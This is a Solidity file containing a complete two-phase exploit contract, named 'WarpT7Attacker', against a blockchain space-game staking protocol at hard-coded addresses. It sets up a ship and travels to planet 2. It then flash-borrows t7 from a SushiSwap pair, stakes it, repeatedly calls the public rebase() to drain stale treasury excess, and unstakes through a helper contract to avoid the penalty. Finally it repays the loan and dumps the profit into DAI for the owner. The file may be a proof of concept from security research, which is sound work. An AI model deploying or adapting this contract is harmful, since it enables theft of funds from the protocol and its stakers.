// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IUniswapV2Pair {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}
interface IMarketplace { function buyShip(uint256) external; }
interface IPartsSeller { function buyPart(uint256 amount, address principle, uint8 partType) external; }
interface IPartsControl {
    function getCounter() external view returns (uint256);
    function getPartInfo(uint256) external view returns (uint256, uint8);
}
interface IStarshipControl { function fuelUp(uint256, uint256, uint256) external; }
interface IPlanets {
    function travelTo(uint256, uint256) external;
    function onPlanet(address, uint256) external view returns (bool);
    function getDockedInfo(uint256) external view returns (uint256, uint256, uint256);
}
interface IStaking {
    function stake(uint256, address) external returns (bool);
    function unstake(uint256, bool) external;
    function rebase() external;
}

contract T7Unstaker {
    IERC20 immutable swarp;
    IStaking immutable staking;
    IERC20 immutable t7;
    constructor(IERC20 _swarp, IStaking _staking, IERC20 _t7) {
        swarp = _swarp; staking = _staking; t7 = _t7;
    }
    function unstakeAll() external {
        uint256 bal = swarp.balanceOf(address(this));
        swarp.approve(address(staking), bal);
        staking.unstake(bal, false);
        t7.transfer(msg.sender, t7.balanceOf(address(this)));
    }
}

/// @title EX-432 Warp t7 stale-excess exploit helper
/// @notice Permissionless two-phase execution:
///   Phase 1: buy listed ship 28, buy 10 cheap FUEL parts, fuel to 10,000 (1h min travel), travel to planet 2.
///   Phase 2 (after arrival): atomic flash-borrow of t7, stake on pool C, public rebases drain stale excess,
///            unstake through fresh helper (no 2% penalty), repay flash swap, dump leftover t7 into pair for DAI.
contract WarpT7Attacker {
    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return 0x150b7a02;
    }

    address payable public immutable owner;
    IERC20 constant DAI = IERC20(0x8f3Cf7ad23Cd3CaDbD9735AFf958023239c6A063);
    IERC20 constant T7 = IERC20(0x74f2FdE099061460ead6C04a6b374Cb739d2141e);
    IUniswapV2Pair constant PAIR = IUniswapV2Pair(0x33CE2f3762705CEB9f7d2489a42819F74695A6c1);
    IMarketplace constant MARKET = IMarketplace(0xa7349c994b9adb052fFB6aC01E019e95cfBe5309);
    IPartsSeller constant SELLER = IPartsSeller(0x67b6f00a3F730e6008ce60deFfA873022aB6a8e8);
    IPartsControl constant PARTSCTL = IPartsControl(0x65f5c18d9Fcc58794df58B6e58D47d9e360ED0D9);
    IStarshipControl constant SHIPCTL = IStarshipControl(0x8CBb61F23F6deb465CA49097cB5732A9B9505CA3);
    IPlanets constant PLANETS = IPlanets(0x11066d990140083CD74d1F2B67ca7dfDae28aedB);
    IStaking constant STAKING = IStaking(0x196c3DdE34a9A692F06387E39381feDeD86d123a);
    IERC20 constant SWARP = IERC20(0xdE1891303e13e55374870ADd3EbB3c3007524b05);
    T7Unstaker public immutable unstaker;

    uint256 public constant SHIP_ID = 28;
    uint256 public constant PART_PAY = 1e14;       // 0.0001 DAI per FUEL part -> 1000 units
    uint256 public constant TARGET_FUEL = 10000;   // reaches minTravelTime 3600s for planet 2 (2 hops)
    uint256 public constant MAX_PARTS = 20;
    uint256 public fuelAdded;
    uint256 public partsBought;

    event ShipReady(uint256 arrivalTime, uint256 fuelAdded, uint256 partsBought);
    event AttackDone(uint256 t7LeftoverSold, uint256 daiToOwner);

    constructor() {
        owner = payable(msg.sender);
        unstaker = new T7Unstaker(SWARP, STAKING, T7);
    }

    modifier onlyOwner() {
        require(msg.sender == owner, "owner only");
        _;
    }

    /// @notice Phase 1: buy ship 28, buy/fuel cheap FUEL parts to 10,000, travel to planet 2.
    function setupShip() external onlyOwner {
        require(DAI.balanceOf(address(this)) >= 251e15, "need >=0.251 DAI");
        DAI.approve(address(MARKET), type(uint256).max);
        MARKET.buyShip(SHIP_ID);
        DAI.approve(address(SELLER), type(uint256).max);
        for (uint256 i = 0; i < MAX_PARTS && fuelAdded < TARGET_FUEL; i++) {
            uint256 id = PARTSCTL.getCounter();
            SELLER.buyPart(PART_PAY, address(DAI), 3);
            (uint256 amt, ) = PARTSCTL.getPartInfo(id);
            require(amt > 0, "zero fuel part");
            SHIPCTL.fuelUp(SHIP_ID, id, amt);
            fuelAdded += amt;
            partsBought += 1;
        }
        require(fuelAdded >= TARGET_FUEL, "not enough fuel");
        PLANETS.travelTo(2, SHIP_ID);
        (uint256 arrival, uint256 planetId, ) = PLANETS.getDockedInfo(SHIP_ID);
        require(planetId == 2, "not on planet 2");
        emit ShipReady(arrival, fuelAdded, partsBought);
    }

    /// @notice Phase 2 single atomic tx: flash-borrow x t7, stake/rebase/unstake/repay, dump leftover for DAI.
    function attackAndSell(uint256 x) external onlyOwner {
        require(x > 0, "x=0");
        require(PLANETS.onPlanet(address(this), 2), "not arrived on planet 2");
        PAIR.swap(x, 0, address(this), hex"01");
        _sellLeftover();
    }

    function uniswapV2Call(address sender, uint256 amount0, uint256, bytes calldata) external {
        require(msg.sender == address(PAIR) && sender == address(this), "only pair callback");
        uint256 x = amount0;
        require(PLANETS.onPlanet(address(this), 2), "not on planet 2");
        T7.approve(address(STAKING), x);
        STAKING.stake(x, address(this));
        // Public rebase() is permissionless; repeats until treasury excess is exhausted (last call reverts).
        for (uint256 i = 0; i < 200; i++) {
            try STAKING.rebase() {} catch { break; }
        }
        uint256 sBal = SWARP.balanceOf(address(this));
        SWARP.transfer(address(unstaker), sBal);
        unstaker.unstakeAll();
        // Sushi V2 flash-swap 0.3% fee, round up +1 wei.
        T7.transfer(address(PAIR), (x * 1000 + 996) / 997 + 1);
    }

    function _sellLeftover() internal {
        uint256 bal = T7.balanceOf(address(this));
        if (bal == 0) return;
        T7.transfer(address(PAIR), bal);
        (uint112 r0, uint112 r1, ) = PAIR.getReserves();
        uint256 out = (bal * 997 * uint256(r1)) / (uint256(r0) * 1000 + bal * 997);
        PAIR.swap(0, out, address(this), new bytes(0));
        uint256 daiBal = DAI.balanceOf(address(this));
        DAI.transfer(owner, daiBal);
        emit AttackDone(bal, daiBal);
    }

    /// @notice Recover any leftover T7/DAI/tokens (post-run cleanup).
    function recover(address token) external onlyOwner {
        if (token == address(0)) {
            (bool ok, ) = owner.call{value: address(this).balance}("");
            require(ok, "eth");
        } else {
            IERC20 t = IERC20(token);
            t.transfer(owner, t.balanceOf(address(this)));
        }
    }
}
